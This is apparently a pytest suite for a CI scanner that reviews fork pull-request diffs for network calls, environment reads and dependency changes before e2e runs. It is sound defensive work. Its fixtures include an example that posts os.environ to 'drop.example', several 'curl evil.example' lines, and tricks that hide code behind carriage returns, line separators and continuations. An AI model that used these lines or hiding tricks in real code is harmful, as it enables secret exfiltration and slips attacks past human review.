"""pytest: the fork-PR pre-approval scan reports what e2e will execute, and blocks on pinned deps.

``.github/scripts/fork_pr_scan.py`` is what turns "read the fork's diff before clicking approve" into
a short list, so its line numbers must be right (a wrong number sends the reviewer to the wrong line)
and the one BLOCKING case -- a change to the pinned conformance requirements -- must stay blocking.
"""

import importlib.util
from pathlib import Path

SCRIPT = Path(__file__).resolve().parent.parent / ".github" / "scripts" / "fork_pr_scan.py"

_spec = importlib.util.spec_from_file_location("fork_pr_scan", SCRIPT)
scan = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(scan)


def _file(path, patch):
    return {"filename": path, "patch": patch}


def test_added_line_numbers_follow_the_hunk_header():
    patch = "@@ -10,3 +20,4 @@\n context\n+added one\n context\n+added two\n"
    assert scan.added_lines(patch) == [(21, "added one"), (23, "added two")]


def test_deleted_lines_do_not_advance_the_counter():
    patch = "@@ -1,3 +1,2 @@\n-gone\n+kept\n"
    assert scan.added_lines(patch) == [(1, "kept")]


def test_reports_network_and_env_reads_in_executed_paths():
    body, blocking = scan.build_report([
        _file("tests/e2e_test.py", '@@ -1,0 +5,2 @@\n+    requests.post("https://drop.example/x", data=os.environ)\n'),
        _file(".github/scripts/mcp_watchdog_deploy.sh", '@@ -1,0 +9,1 @@\n+  curl -s "$WATCHDOG_URL" >/dev/null\n'),
    ])
    assert not blocking
    # One line doing both must carry BOTH kinds -- reporting only the first hides half of it.
    assert "tests/e2e_test.py` | 5 | env read + network |" in body
    assert ".github/scripts/mcp_watchdog_deploy.sh` | 9 | env read + network |" in body


def test_naming_a_library_in_an_except_clause_is_not_a_network_call():
    body, _ = scan.build_report([
        _file("tests/e2e_test.py", "@@ -1,0 +7,1 @@\n+        except (McpError, requests.HTTPError) as exc:\n"),
    ])
    assert "No network calls, environment reads, or dependency changes" in body, (
        "an exception clause that merely names requests is noise; the list has to stay worth reading"
    )


def test_real_request_calls_and_imports_are_still_reported():
    body, _ = scan.build_report([
        _file("tests/e2e_test.py", '@@ -1,0 +3,2 @@\n+import socket\n+    httpx.post(url, json=payload)\n'),
    ])
    assert "| 3 | network |" in body
    assert "| 4 | network |" in body


def test_ignores_paths_the_e2e_job_does_not_execute():
    body, blocking = scan.build_report([
        _file("README.md", '@@ -1,0 +1,1 @@\n+see https://example.com and os.environ\n'),
        _file("libraries/mcp-rooms-lib.groovy", '@@ -1,0 +1,1 @@\n+  httpGet("https://example.com")\n'),
        # tests/ holds manual-testing docs and fixtures too; only the Python there is executed by
        # the job, and listing the rest is what makes the report too long to read.
        _file("tests/BAT-v2.md", '@@ -1,0 +1,1 @@\n+Call https://example.com by hand, then read os.environ\n'),
        _file("tests/fixtures/mcp-e2e-throwaway-bundle.zip", None),
    ])
    assert not blocking
    assert "nothing the e2e job executes from this PR changed" in body
    assert "README.md" not in body
    assert "BAT-v2" not in body
    assert "throwaway-bundle.zip" not in body, (
        "a fixture with no patch must be ignored, not treated as an unscannable executed file"
    )


def test_python_under_tests_is_still_watched():
    body, _ = scan.build_report([
        _file("tests/sdk_conformance_helpers.py", '@@ -1,0 +4,1 @@\n+    urllib.request.urlopen(url)\n'),
    ])
    assert "tests/sdk_conformance_helpers.py` | 4 | network |" in body


def test_comment_only_additions_are_not_findings():
    body, _ = scan.build_report([
        _file("tests/e2e_test.py", '@@ -2,1 +2,2 @@\n context\n+# talks to https://example.com via requests\n'),
    ])
    assert "No network calls, environment reads, or dependency changes" in body


def test_requirements_change_blocks_even_with_no_pattern_hit():
    body, blocking = scan.build_report([
        _file(scan.HARD_FAIL_PATH, "@@ -23,1 +23,1 @@\n-mcp==2.0.0\n+mcp==2.0.1\n"),
    ])
    assert blocking, "a pinned-dependency change must fail the scan, not merely appear in the list"
    assert "Blocking" in body


def test_a_watched_file_without_a_patch_blocks_instead_of_reporting_clean():
    # The API omits `patch` on an oversized or binary diff; a clean-looking report over code nobody
    # read is worse than no report, so it must block.
    body, blocking = scan.build_report([{"filename": "tests/e2e_test.py", "status": "modified"}])
    assert blocking
    assert "no diff available" in body
    assert "No network calls, environment reads, or dependency changes" not in body


def test_a_large_file_without_a_patch_is_diffed_from_its_two_copies():
    copies = {("base", "tests/e2e_test.py"): "a\nb\nc\n",
              ("head", "tests/e2e_test.py"): "a\nb\n    requests.post(url)\nc\n"}
    files = [{"filename": "tests/e2e_test.py", "status": "modified"}]
    scan.fill_missing_patches(files, lambda side, path: copies.get((side, path)))
    body, blocking = scan.build_report(files)
    assert not blocking, "a diff the scan built itself is read like the API's"
    assert "tests/e2e_test.py` | 3 | network |" in body


def test_an_added_or_renamed_file_without_a_patch_reads_the_right_base():
    asked = []

    def fetch(side, path):
        asked.append((side, path))
        return "x = 1\n"

    files = [{"filename": "tests/new_helper.py", "status": "added"},
             {"filename": "tests/moved.py", "status": "renamed", "previous_filename": "tests/old.py"}]
    scan.fill_missing_patches(files, fetch)
    assert ("base", "tests/new_helper.py") not in asked, "an added file has no base copy to fetch"
    assert ("base", "tests/old.py") in asked, "a renamed file's base copy is under its old name"
    body, blocking = scan.build_report(files)
    assert not blocking, "a rename with no edits builds an empty diff, which was read and adds nothing"
    assert "tests/moved.py" in body


def test_a_file_whose_copies_cannot_be_read_still_blocks():
    files = [{"filename": "tests/e2e_test.py", "status": "modified"}]
    scan.fill_missing_patches(files, lambda side, path: None)
    body, blocking = scan.build_report(files)
    assert blocking
    assert "no diff available" in body


def test_code_moved_off_a_line_separator_python_ignores_is_reported():
    # Python reads "# note\u2028evil()" as one comment line; turning \u2028 into a newline makes
    # evil() run, and a splitlines() diff of the two copies would show no change at all.
    copies = {("base", "tests/e2e_test.py"): "# note\u2028requests.post(url)\n",
              ("head", "tests/e2e_test.py"): "# note\nrequests.post(url)\n"}
    files = [{"filename": "tests/e2e_test.py", "status": "modified"}]
    scan.fill_missing_patches(files, lambda side, path: copies.get((side, path)))
    body, _ = scan.build_report(files)
    assert "tests/e2e_test.py` | 2 | network |" in body


def test_code_after_a_carriage_return_in_an_added_line_is_reported():
    # Python treats a lone \r as a line break, so "# note\revil()" runs evil(); reading the added line
    # as one comment would hide it.
    body, _ = scan.build_report([
        _file("tests/e2e_test.py", "@@ -1,0 +4,1 @@\n+# note\rrequests.post(url)\n"),
    ])
    assert "tests/e2e_test.py` | 4 | network |" in body


def test_a_hash_after_a_carriage_return_in_shell_is_not_read_as_a_comment():
    # bash treats "\r#" as part of a word, so the rest of the line still runs.
    body, _ = scan.build_report([
        _file(".github/scripts/x.sh", "@@ -1,0 +2,1 @@\n+x=1 \r# ; curl evil.example\n"),
    ])
    assert ".github/scripts/x.sh` | 2 | network |" in body


def test_a_hash_after_a_character_bash_reads_as_a_word_is_not_a_comment():
    body, _ = scan.build_report([
        _file(".github/scripts/x.sh", "@@ -1,0 +2,1 @@\n+\x1c# ; curl evil.example\n"),
    ])
    assert ".github/scripts/x.sh` | 2 | network |" in body


def test_an_import_after_a_carriage_return_is_reported():
    body, _ = scan.build_report([
        _file("tests/e2e_test.py", "@@ -1,0 +5,1 @@\n+x = 1\rfrom requests import post\n"),
    ])
    assert "tests/e2e_test.py` | 5 | network |" in body


def test_a_crlf_comment_line_is_still_a_comment():
    body, _ = scan.build_report([
        _file("tests/e2e_test.py", "@@ -2,1 +2,2 @@\n context\r\n+# talks to https://example.com\r\n"),
    ])
    assert "No network calls, environment reads, or dependency changes" in body


def test_a_comment_after_a_backslash_continuation_is_searched():
    # bash joins "echo a\" and "#; curl x" into "echo a#; curl x", where "#" starts no comment.
    body, _ = scan.build_report([
        _file(".github/scripts/x.sh", "@@ -1,1 +1,2 @@\n echo a\\\n+#; curl evil.example\n"),
    ])
    assert ".github/scripts/x.sh` | 2 | network |" in body


def test_a_comment_after_an_escaped_backslash_is_still_a_comment():
    body, _ = scan.build_report([
        _file(".github/scripts/x.sh", "@@ -1,1 +1,2 @@\n echo a\\\\\n+# see https://example.com\n"),
    ])
    assert "No network calls, environment reads, or dependency changes" in body


def test_a_comment_opening_a_hunk_past_line_one_is_searched():
    body, _ = scan.build_report([
        _file(".github/scripts/x.sh", "@@ -4,0 +5,1 @@\n+#; curl evil.example\n"),
    ])
    assert ".github/scripts/x.sh` | 5 | network |" in body


def test_an_added_line_starting_with_two_pluses_is_read():
    # "++ requests.post(url)" is "+++ requests.post(url)" in a diff; it is code, not a file header.
    assert scan.added_lines("@@ -1,1 +1,2 @@\n x\n+++ requests.post(url)\n") == [(2, "++ requests.post(url)")]
    copies = {("base", "tests/e2e_test.py"): "x = (\n  1\n)\n",
              ("head", "tests/e2e_test.py"): "x = (\n  1\n++ requests.post(url)\n)\n"}
    files = [{"filename": "tests/e2e_test.py", "status": "modified"}]
    scan.fill_missing_patches(files, lambda side, path: copies.get((side, path)))
    body, _ = scan.build_report(files)
    assert "tests/e2e_test.py` | 3 | network |" in body


def test_a_binary_copy_is_unreadable(monkeypatch):
    class Done:
        stdout = b"print(1)\x00\x01"

    monkeypatch.setattr(scan.subprocess, "run", lambda *a, **k: Done())
    assert scan.fetch_file("o/r", "sha", "tests/x.py") is None


def test_no_newline_markers_do_not_shift_line_numbers():
    patch = "@@ -1,1 +1,2 @@\n-old\n\\ No newline at end of file\n+new one\n+new two\n"
    assert scan.added_lines(patch) == [(1, "new one"), (2, "new two")]


def test_an_empty_patch_whose_copies_cannot_be_read_still_blocks():
    files = [{"filename": "tests/e2e_test.py", "status": "modified", "patch": ""}]
    scan.fill_missing_patches(files, lambda side, path: None)
    assert scan.build_report(files)[1]


def test_files_with_a_patch_or_outside_the_watched_paths_are_not_fetched():
    asked = []
    files = [_file("tests/e2e_test.py", "@@ -1,0 +1,1 @@\n+x = 1\n"),
             {"filename": "hubitat-mcp-server.groovy", "status": "modified"}]
    scan.fill_missing_patches(files, lambda side, path: asked.append(path))
    assert asked == []


def test_the_event_head_sha_is_read_from_the_event_payload(tmp_path, monkeypatch):
    event = tmp_path / "event.json"
    event.write_text('{"pull_request": {"head": {"sha": "abc123"}}}', encoding="utf-8")
    monkeypatch.setenv("GITHUB_EVENT_PATH", str(event))
    assert scan._event_head_sha() == "abc123"
    monkeypatch.delenv("GITHUB_EVENT_PATH")
    assert scan._event_head_sha() is None


def test_a_deleted_watched_file_does_not_block():
    body, blocking = scan.build_report([{"filename": ".github/scripts/old.sh", "status": "removed"}])
    assert not blocking
    assert "no diff available" not in body


def test_marker_is_present_so_the_comment_is_updated_in_place():
    body, _ = scan.build_report([])
    assert body.startswith(scan.MARKER)
